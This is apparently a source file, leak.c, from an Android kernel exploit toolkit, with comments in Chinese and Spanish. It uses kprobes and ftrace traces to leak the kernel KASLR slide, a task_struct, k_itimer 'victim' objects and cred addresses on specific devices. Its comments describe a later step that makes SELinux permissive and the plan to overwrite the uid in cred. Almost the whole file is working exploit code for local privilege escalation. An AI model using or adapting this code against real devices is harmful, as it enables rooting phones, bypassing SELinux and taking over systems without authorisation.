/*
 * leak.c -- slide / task_struct / k_itimer 泄漏 + pfn 合理性校验
 *
 * 与 xring 原版的差异（都是 miro 实测逼出来的）：
 *
 *   1. alloc_posix_timer 在 6.6 里是 static 且被内联，符号不存在。
 *      => 不用 kretprobe，改用 kmem_cache_alloc 的 call_site 过滤。
 *   2. call_site 是每个构建的常量，比 bytes_req 更可靠（不会撞别的缓存）。
 *      call_site = do_timer_create + 0xa8 + slide。
 *   3. 文本 trace 里混有 MIUI bcc 探针，必须按事件名 + pid 过滤，
 *      否则会抓到别人的 task= 字段（曾导致 42GB 的假地址）。
 */

#include "miro.h"

#include <fcntl.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/syscall.h>
#include <time.h>

/*
 * 1 = perfil lagos (moto g06): kprobe_events no accesible para shell.
 * La capa slide/cred se sustituye por records kmem_cache_alloc
 * (src/lagos_leak.c); task_struct exige dejar SELinux permissive antes
 * (plant --target selinux) y entonces la ruta kprobe original sirve.
 */
int g_lagos = 0;

static uint64_t at(uint64_t link)
{
	return link + g_slide;
}

/* ------------------------------------------------------------------ slide */

/*
 * 用 kprobe 抓 __arm64_sys_getpid 的 %pc。
 *
 * 内核会在 trace 里打印 (__arm64_sys_getpid+0x0/0x30)，说明命中的是
 * 函数入口，所以 runtime(link) = ip - slide 直接成立。
 */
int leak_slide_once(uint64_t *slide_out)
{
	uint64_t ip = 0;
	long self = (long)syscall(SYS_gettid);
	int rc;

	(void)tracing_set(0);
	(void)trace_clear();

	rc = kprobe_add("khl", "slide", "__arm64_sys_getpid ip=%pc:x64", false);
	if (rc) {
		ERR("kprobe_add(slide) = %d (%s)", rc, strerror(-rc));
		return rc;
	}
	if (!kprobe_exists("khl", "slide")) {
		ERR("探针未出现在 kprobe_events 里");
		(void)kprobe_del("khl", "slide");
		return -EIO;
	}
	rc = ev_arm("khl", "slide");
	if (rc) {
		ERR("ev_arm(slide) = %d", rc);
		(void)kprobe_del("khl", "slide");
		return rc;
	}

	/* arm 完之后再清一次，只留下真正的触发记录 */
	(void)trace_clear();
	(void)syscall(SYS_getpid);
	usleep(50000);

	/* 事件名不带 group，另外用符号名做钢点 */
	(void)trace_grab_hex_pid("slide", "(__arm64_sys_getpid+", "ip=0x",
				 self, &ip);
	if (!ip)
		(void)trace_grab_hex("slide", "(__arm64_sys_getpid+",
				     "ip=0x", &ip);

	ev_disarm("khl", "slide");
	(void)kprobe_del("khl", "slide");

	if (!ip) {
		ERR("未从 trace 取到 ip= （pid=%ld）", self);
		ERR("事件节点：");
		trace_debug_event("khl", "slide");
		ERR("trace 中以 slide 为名的行：");
		trace_debug_dump("slide", 5);
		ERR("trace 中所有 ip=0x 行：");
		trace_debug_dump("ip=0x", 5);
		return -ENOENT;
	}
	if (!is_kptr4(ip)) {
		ERR("ip=0x%" PRIx64 " 不是内核代码地址（需 4 字节对齐）", ip);
		return -EINVAL;
	}

	g_slide = ip - MIRO_LINK_GETPID;
	*slide_out = g_slide;

	LOG("[slide] ip=0x%" PRIx64, ip);
	LOG("[slide] slide=0x%" PRIx64 "  2MiB-align=%s  64KiB-align=%s",
	    g_slide, (g_slide % 0x200000ULL) ? "NO" : "OK",
	    (g_slide % 0x10000ULL) ? "NO" : "OK");

	if (g_slide % 0x200000ULL) {
		ERR("slide 不是 2MiB 对齐 —— 链接地址或符号取错了");
		return -EINVAL;
	}
	return 0;
}

/*
 * 带重试的 slide 泄露。
 *
 * rss_stat 的 trigger 是“每任务计数跨阈值才发事件”，存在小概率
 * 整轮没踢动的情况（实测偶发 1 次失败）。重试几次比反复手动重跑划算。
 */
int leak_slide(uint64_t *slide_out)
{
	int attempt;
	int rc = 0;

	if (g_lagos)
		return lagos_slide(slide_out);

	for (attempt = 1; attempt <= 3; attempt++) {
		uint64_t s = 0;

		rc = leak_slide_once(&s);
		if (rc == 0) {
			if (attempt > 1)
				LOG("[slide] 第 %d 次尝试成功", attempt);
			*slide_out = s;
			return 0;
		}
		if (attempt < 3)
			LOG("[slide] 第 %d 次失败，重试", attempt);
	}
	return rc;
}

/* ------------------------------------------------------------------ task */

/*
 * kprobe __set_task_comm 的 x0。
 *
 * 这个函数在任何任务 exec / 改 comm 时都会触发，所以必须按 pid 过滤，
 * 否则可能抓到别的进程（实际踩过：抓到了 MIUI bcc 探针的字段）。
 */
int leak_task(uint64_t slide, uint64_t *task_out)
{
	if (g_lagos && access(MIRO_KPROBE_EVENTS, W_OK) != 0) {
		/*
		 * Antes era un -ENOSYS incondicional: “task_struct va por
		 * kmem_cache_alloc_node y ese evento no existe”. Razonamiento
		 * erróneo: leak_task no usa el evento de alloc, usa un kprobe
		 * en __set_task_comm (x0 = task) que funciona igual en lagos.
		 * El único bloqueo real era SELinux sobre kprobe_events.
		 * Ahora se comprueba de verdad: si es escribible (p.ej.
		 * permissive + chmod, o ya uid 0), se sigue por la vía miro.
		 */
		ERR("[lagos] leak_task necesita kprobe_events escribible");
		ERR("[lagos] Deja SELinux permissive primero: "
		    "khleak plant --target selinux  (sólo necesita el slide)");
		return -ENOSYS;
	}

	uint64_t t = 0;
	long tpid = -1;
	char comm[32] = { 0 };
	const char *old_name = "khl-task-a";
	long self = (long)syscall(SYS_gettid);
	int have_str = 1;
	int have_tpid = 1;
	int strict_grid = 0;
	int rc;

	g_slide = slide;
	(void)tracing_set(0);
	(void)trace_clear();

	/* 设一个独特名字，让 trace 行里的 comm 容易辨认 */
	(void)prctl(PR_SET_NAME, "khl-task-a", 0, 0, 0);

	/*
	 * 同一个探针多挂两个 fetch，做【内核侧】自校验：
	 *
	 *   comm = *(tsk + MIRO_TASK_COMM)   应当还是改名前的名字
	 *   tpid = *(tsk + MIRO_TASK_PID)    应当等于本线程 tid
	 *
	 * 【为什么必需】
	 * 只看 task=0x... 无法判断它是不是 task_struct：
	 * 错地址也同样是个合法的内核指针。而 comm/pid 是从那块内存
	 * 读回来的值——读对了，指针和偏移就同时被证明。
	 *
	 * 退化阶梯：comm+tpid → tpid → 无校验。
	 * 只剩“无校验”时，后面强制要求 slab 格点也通过。
	 */
	{
		char spec[160];

		snprintf(spec, sizeof(spec),
			 "__set_task_comm task=%%x0:x64"
			 " comm=+0x%x(%%x0):string tpid=+0x%x(%%x0):u32",
			 MIRO_TASK_COMM, MIRO_TASK_PID);
		rc = kprobe_add("khl", "task", spec, false);
		if (rc) {
			ERR("kprobe_add(task, comm+tpid) = %d（%s），去掉 :string",
			    rc, strerror(-rc));
			snprintf(spec, sizeof(spec),
				 "__set_task_comm task=%%x0:x64"
				 " tpid=+0x%x(%%x0):u32",
				 MIRO_TASK_PID);
			rc = kprobe_add("khl", "task", spec, false);
			have_str = 0;
		}
		if (rc) {
			ERR("kprobe_add(task, tpid) = %d（%s），退到无自校验",
			    rc, strerror(-rc));
			rc = kprobe_add("khl", "task",
					"__set_task_comm task=%x0:x64", false);
			have_str = 0;
			have_tpid = 0;
		}
	}
	if (rc) {
		ERR("kprobe_add(task) = %d (%s)", rc, strerror(-rc));
		return rc;
	}
	if (!kprobe_exists("khl", "task")) {
		ERR("探针未注册成功");
		(void)kprobe_del("khl", "task");
		return -EIO;
	}
	rc = ev_arm("khl", "task");
	if (rc) {
		ERR("ev_arm(task) = %d", rc);
		(void)kprobe_del("khl", "task");
		return rc;
	}

	(void)trace_clear();
	(void)prctl(PR_SET_NAME, "khl-task-b", 0, 0, 0);
	usleep(50000);

	/*
	 * 探针在 __set_task_comm 的【入口】触发，此时 tsk->comm 还是旧名，
	 * 所以拿 "khl-task-a" 去比对（不是 khl-task-b）。
	 * 这恰好变成了一个强校验：能读到旧名，就说明 x0 真是那个 tsk、
	 * 且 MIRO_TASK_COMM 这个偏移也对。
	 */
	(void)trace_grab_htask("task", self, &t,
			       have_tpid ? &tpid : NULL,
			       have_str ? comm : NULL, sizeof(comm));

	ev_disarm("khl", "task");
	(void)kprobe_del("khl", "task");

	if (!t) {
		ERR("未从 trace 取到 task=（本 pid=%ld）", self);
		ERR("事件节点：");
		trace_debug_event("khl", "task");
		trace_debug_dump("task=", 8);
		return -ENOENT;
	}
	if (!is_kptr(t)) {
		ERR("task=0x%" PRIx64 " 不是内核指针", t);
		return -EINVAL;
	}

	/* 自校验①：最硬的一条 —— 内核读回的 task->pid 必须等于本线程 tid */
	if (have_tpid) {
		if (tpid != self) {
			ERR("[task] 自校验失败：task+%#x 读出 pid=%ld，期望 %ld",
			    MIRO_TASK_PID, tpid, self);
			ERR("[task] => 指针或 task_pid 偏移错了，按它写会弄坏内核内存。中止。");
			trace_debug_dump("task", 6);
			return -EIO;
		}
	} else {
		ERR("[task] 未能读取 task->pid（探针退化），改用 slab 格点严格校验");
		strict_grid = 1;
	}

	/* 自校验②：comm 必须还是改名前的名字（取到了就必须对） */
	if (have_str && strcmp(comm, old_name)) {
		ERR("[task] comm 不符：task+%#x 读出 \"%s\"，期望 \"%s\"",
		    MIRO_TASK_COMM, comm, old_name);
		trace_debug_dump("task", 6);
		return -EIO;
	}

	/*
	 * 自校验③：slab 格点。
	 *
	 * 【注意】这一条依赖 MIRO_LINEAR_BASE 和 slab 几何常量，
	 * 而 linear_base 是从旧 build 继承下来的、尚未在设备上验证。
	 * 所以它只能当辅助证据：pid 已经对上了就不能因为这一条否定地址；
	 * 只有 pid 没取到时才把它当硬指标。
	 */
	{
		uint64_t mask = (uint64_t)(MIRO_TASK_SLAB_SIZE - 1);
		uint64_t off = (t - MIRO_LINEAR_BASE) & mask;
		int bad = (off % MIRO_TASK_STRUCT_SIZE) != 0;

		LOG("[task] slab offset = 0x%" PRIx64 " = %" PRIu64
		    " (%% %u = %" PRIu64 ") %s",
		    off, off, (unsigned)MIRO_TASK_STRUCT_SIZE,
		    off % MIRO_TASK_STRUCT_SIZE,
		    bad ? (strict_grid ? "<<< 异常" :
			   "(仅参考，见下)") : "OK");
		if (bad) {
			if (strict_grid) {
				ERR("[task] slab 格点不符且无 pid 校验，中止");
				return -EIO;
			}
			ERR("[task] 注意：格点不符只说明 linear_base / slab 几何常量"
			    "可能不对，不能据此否定上面已由 pid 验证过的地址");
			ERR("[task] 已知反例：piano 上 task_struct objsize = 5312"
			    "（= 4800 + android_arch_task_struct_size 512）。"
			    "若这里的偏移正好是 5312 的整数倍，本 build 也是 5312；"
			    "用 root 跑 `khleak profile` 读 slabinfo 可确认");
		}
	}

	*task_out = t;
	{
		char cbuf[48];

		if (have_str)
			snprintf(cbuf, sizeof(cbuf), " comm=\"%s\"", comm);
		else
			snprintf(cbuf, sizeof(cbuf), " comm=?");
		LOG("[task] task_struct = 0x%" PRIx64 " (pid=%ld%s 已校验)",
		    t, have_tpid ? tpid : -1, cbuf);
	}
	LOG("[task] +cred = 0x%" PRIx64 "  +real_cred = 0x%" PRIx64
	    "  +comm = 0x%" PRIx64,
	    t + MIRO_TASK_CRED, t + MIRO_TASK_REAL_CRED, t + MIRO_TASK_COMM);
	return 0;
}

/* ------------------------------------------------------------------ k_itimer */

/*
 * 从 kmem_cache_alloc 的 raw 记录里，按 call_site 取出 k_itimer 地址。
 *
 * 记录布局（struct trace_event_raw_kmem_cache_alloc，6.6）：
 *   +0x00 trace_entry (8B)
 *   +0x08 call_site   (8B)  <- _RET_IP_
 *   +0x10 ptr         (8B)  <- 分配到的对象
 *   +0x18 bytes_req   (8B)
 *   +0x20 bytes_alloc (8B)
 *   +0x28 gfp_flags / node
 *
 * 扫到 call_site 落在偏移 i 时：ptr = i+8，bytes_req = i+16。
 * （早期版本误写成 i+24，那是 bytes_alloc，会导致全部漏判。）
 */
int leak_kitimer(uint64_t slide, int index, int count, uint64_t *kva_out)
{
	uint64_t site;
	uint8_t *buf = NULL;
	size_t used;
	ssize_t got = 0;
	int cpu;
	int n = 0;
	int i;
	int made = 0;
	int rc;

	g_slide = slide;
	site = at(MIRO_LINK_TIMER);

	/*
	 * 必须先绑核：记录落在进程实际运行的 CPU 上，读错核就是空缓冲。
	 * 重启后进程可能落在任何一颗核上，所以不能写死 cpu0。
	 */
	cpu = pin_any_cpu();
	if (cpu < 0)
		LOG("[ktimer] 绑核失败，将扫所有 CPU（较慢）");
	else
		LOG("[ktimer] pinned to cpu%d", cpu);

	(void)buffer_set_kb(16384);
	(void)trace_clear();

	rc = ev_arm("kmem", "kmem_cache_alloc");
	if (rc) {
		ERR("无法打开 kmem_cache_alloc（trigger 不可写？rc=%d）", rc);
		return rc;
	}

	(void)tracing_set(0);
	(void)trace_clear();
	(void)tracing_set(1);

	/* 每个 timer_create 都会走 do_timer_create -> kmem_cache_alloc */
	{
		timer_t *ids = calloc((size_t)count, sizeof(*ids));
		struct sigevent ev;

		if (!ids) {
			ev_disarm("kmem", "kmem_cache_alloc");
			return -ENOMEM;
		}
		memset(&ev, 0, sizeof(ev));
		ev.sigev_notify = SIGEV_NONE;

		for (i = 0; i < count; i++) {
			if (timer_create(CLOCK_THREAD_CPUTIME_ID, &ev,
					 &ids[i]))
				break;
			made++;
		}
		(void)tracing_set(0);

		if (cpu >= 0)
			got = raw_read_cpu(cpu, &buf, 8U << 20);

		for (i = 0; i < made; i++)
			timer_delete(ids[i]);
		free(ids);
	}

	ev_disarm("kmem", "kmem_cache_alloc");

	LOG("[ktimer] created=%d  raw=%zd  call_site=0x%" PRIx64,
	    made, got, site);

	if (got < 0) {
		ERR("读 raw trace 失败: %d (%s)", (int)got,
		    strerror((int)-got));
		return (int)got;
	}

	{
		uint64_t *hits = calloc((size_t)count, sizeof(*hits));
		struct raw_scan_stat st;

		if (!hits)
			return -ENOMEM;

		used = (size_t)got;
		n = raw_scan_kmem_alloc(buf, used, site, hits, count, &st);

		/* 单核没拿到，回退扫所有核 */
		if (n == 0) {
			free(buf);
			buf = NULL;
			LOG("[ktimer] 单核 0 命中，尝试所有 CPU");
			n = raw_scan_all_cpus(site, hits, count, &st);
		}

		LOG("[ktimer] records=%u site_hits=%u align_ok=%u "
		    "align_bad=%u bad_payload=%u",
		    st.records, st.site_hits, st.align_ok, st.align_bad,
		    st.bad_payload);

		LOG("[ktimer] matched=%d", n);
		if (n > 0)
			LOG("[ktimer] first=0x%" PRIx64 "  last=0x%" PRIx64,
			    hits[0], hits[n - 1]);

		if (n > index) {
			*kva_out = hits[index];
			LOG("[ktimer] victim[%d] = 0x%" PRIx64 "  (+node=0x%x"
			    " -> 0x%" PRIx64 ")",
			    index, hits[index], MIRO_KITIMER_NODE,
			    hits[index] + MIRO_KITIMER_NODE);
			free(hits);
			free(buf);
			return 0;
		}
		ERR("只匹配到 %d 条，不足 index %d", n, index);
		free(hits);
	}
	free(buf);
	return -ENOENT;
}

/* ------------------------------------------------------------------ cred */

/*
 * leak_cred -- 读出【当前任务的 cred 对象地址】。
 *
 * 【易错】MIRO_TASK_CRED (0x820) 是 task_struct 里 cred 字段的【偏移】，
 * 不是 cred 对象本身。日志里 "[task] +cred = 0x..." 打印的是字段地址，
 * 直接拿它 +0x08 当 uid 会写坏 task_struct 里的其他字段。
 *
 * 正确做法：kprobe __set_task_comm，x0 = tsk，
 * 用 fetch 表达式 `+0x820(%x0):x64` 读 *(tsk + 0x820)。
 *
 * 必须按 pid 过滤：__set_task_comm 对其他进程也会触发。
 */
int leak_cred(uint64_t slide, uint64_t *cred_out)
{
	uint64_t v = 0;
	long self = (long)syscall(SYS_gettid);
	int rc;

	if (g_lagos)
		return lagos_cred(slide, cred_out);

	g_slide = slide;
	(void)tracing_set(0);
	(void)trace_clear();

	(void)prctl(PR_SET_NAME, "khl-cred-a", 0, 0, 0);

	/*
	 * fetch 表达式里的 +0x820 必须跟着 profile 走。
	 * 写死的话换 build 后不报错，只会安静地读 task_struct 里的另一个字段，
	 * 拿到的“cred”是垃圾指针，后面按 cred 去写就是写坏不相干对象。
	 */
	{
		char spec[96];

		snprintf(spec, sizeof(spec),
			 "__set_task_comm cred=+0x%x(%%x0):x64",
			 MIRO_TASK_CRED);
		rc = kprobe_add("khl", "cred", spec, false);
	}
	if (rc) {
		ERR("kprobe_add(cred) = %d (%s)", rc, strerror(-rc));
		return rc;
	}
	if (!kprobe_exists("khl", "cred")) {
		ERR("cred 探针未注册成功");
		(void)kprobe_del("khl", "cred");
		return -EIO;
	}
	rc = ev_arm("khl", "cred");
	if (rc) {
		ERR("ev_arm(cred) = %d", rc);
		(void)kprobe_del("khl", "cred");
		return rc;
	}

	(void)trace_clear();
	(void)prctl(PR_SET_NAME, "khl-cred-b", 0, 0, 0);
	usleep(50000);

	(void)trace_grab_hex_pid("cred", "(__set_task_comm+", "cred=0x",
				 self, &v);

	ev_disarm("khl", "cred");
	(void)kprobe_del("khl", "cred");

	if (!v) {
		ERR("未从 trace 取到 cred=（pid=%ld）", self);
		trace_debug_dump("cred=", 8);
		return -ENOENT;
	}
	if (!is_kptr(v)) {
		ERR("cred=0x%" PRIx64 " 不是内核指针", v);
		return -EINVAL;
	}

	*cred_out = v;
	LOG("[cred] cred 对象 = 0x%" PRIx64 "（uid@+0x%x）", v,
	    MIRO_CRED_UID);
	return 0;
}

/* ------------------------------------------------------------------ pfn */

/*
 * 扫描 /proc/iomem，判断 phys 是否落在某个区间内。
 * 返回 1 命中 / 0 未命中 / -1 不可读。
 * name_out 可选，返回命中的区间名（优先 System RAM）。
 */
int iomem_contains(uint64_t phys, char *name_out, size_t name_cap)
{
	FILE *f = fopen("/proc/iomem", "r");
	char line[256];
	int hit = 0;
	int seen_real = 0;

	if (!f)
		return -1;

	while (fgets(line, sizeof(line), f)) {
		unsigned long long lo, hi;
		char *dash = strchr(line, '-');
		char *colon;

		if (!dash)
			continue;
		colon = strchr(dash, ':');
		if (!colon)
			continue;
		lo = strtoull(line, NULL, 16);
		hi = strtoull(dash + 1, NULL, 16);
		/*
		 * Con kptr_restrict=2 (Android por defecto para shell),
		 * /proc/iomem se LEE pero todas las direcciones salen a 0:
		 * segmentos "000000000000-000000000000". Eso no es un mapa
		 * real; tratarlo como legible hacía que check_pfn rechazara
		 * phys perfectamente válidos (falso negativo garantizado).
		 */
		if (hi > lo)
			seen_real = 1;
		if (phys < lo || phys > hi)
			continue;
		hit = 1;
		if (name_out && name_cap) {
			char *p = colon + 1;

			while (*p == ' ')
				p++;
			p[strcspn(p, "\r\n")] = '\0';
			snprintf(name_out, name_cap, "%s", p);
		}
		if (strstr(colon, "System RAM"))
			break;	/* 优先报 System RAM */
	}
	fclose(f);
	/*
	 * Sin ningún segmento de tamaño > 0 el mapa es inútil: reportar
	 * "no legible" para que check_pfn caiga a los criterios que no
	 * dependen de iomem.
	 */
	return seen_real ? hit : -1;
}

/* 打印 /proc/iomem 里所有 System RAM 区间 */
void iomem_dump_ram(void)
{
	FILE *f = fopen("/proc/iomem", "r");
	char line[256];
	int n = 0;
	uint64_t total = 0;

	if (!f) {
		LOG("/proc/iomem 不可读 (errno=%d)，预计需 root", errno);
		return;
	}
	LOG("System RAM 区间（物理）：");
	while (fgets(line, sizeof(line), f)) {
		unsigned long long lo, hi;
		char *dash;

		if (!strstr(line, "System RAM"))
			continue;
		dash = strchr(line, '-');
		if (!dash)
			continue;
		lo = strtoull(line, NULL, 16);
		hi = strtoull(dash + 1, NULL, 16);
		total += (hi - lo + 1);
		LOG("  %012llx - %012llx  %6llu MB", lo, hi,
		    (hi - lo + 1) >> 20);
		n++;
	}
	fclose(f);
	if (n == 0)
		LOG("  (无可读的 System RAM 行)");
	else
		LOG("  合计 %d 段，%lu MB", n, (unsigned long)(total >> 20));
}

/*
 * 校验一个内核虚拟地址是否像“真的落在映射区的对象”。
 *
 * 三重判据：
 *   1. kva 必须在 linear map 区间 [PAGE_OFFSET, PAGE_END)
 *   2. 反算的 phys 必须 < 2^PA_BITS
 *   3. 若 /proc/iomem 可读，phys 应落在某个区间内（强烈佐证）
 *
 * 【不要】用“pfn < RAM大小/4K”做判据：本机 DRAM 不从 phys 0 连续，
 * 实测主 DRAM 在 0x880000000 起，那种判据会误报。
 */
int check_pfn(uint64_t kva, const char *what)
{
	uint64_t phys, pfn;
	char nm[96] = { 0 };
	int in_iomem;

	if (kva < MIRO_PAGE_OFFSET || kva >= MIRO_PAGE_END) {
		ERR("%s 0x%" PRIx64 " 不在 linear map [0x%" PRIx64
		    ", 0x%" PRIx64 ")", what, (uint64_t)kva,
		    (uint64_t)MIRO_PAGE_OFFSET, (uint64_t)MIRO_PAGE_END);
		return -ERANGE;
	}

	phys = kva - MIRO_LINEAR_BASE;
	pfn = phys >> 12;

	LOG("[pfn] %s kva=0x%" PRIx64 " -> phys=0x%" PRIx64
	    " (%.1f GB) pfn=0x%" PRIx64, what, kva, phys,
	    (double)phys / (1024.0 * 1024.0 * 1024.0), pfn);

	if (phys >= (UINT64_C(1) << MIRO_PA_BITS)) {
		ERR("%s phys 超出 PA_BITS=%d → linear_base 错", what,
		    MIRO_PA_BITS);
		return -ERANGE;
	}

	in_iomem = iomem_contains(phys, nm, sizeof(nm));
	if (in_iomem == 1) {
		LOG("[pfn] → 命中 /proc/iomem: %s", nm);
		return 0;
	}
	if (in_iomem == 0) {
		ERR("%s phys=0x%" PRIx64 " 不在任何 iomem 区间", what, phys);
		return -ERANGE;
	}

	/* iomem 不可读：只能靠前两条判据 */
	LOG("[pfn] → /proc/iomem 不可读，仅通过前两项判据");
	return 0;
}
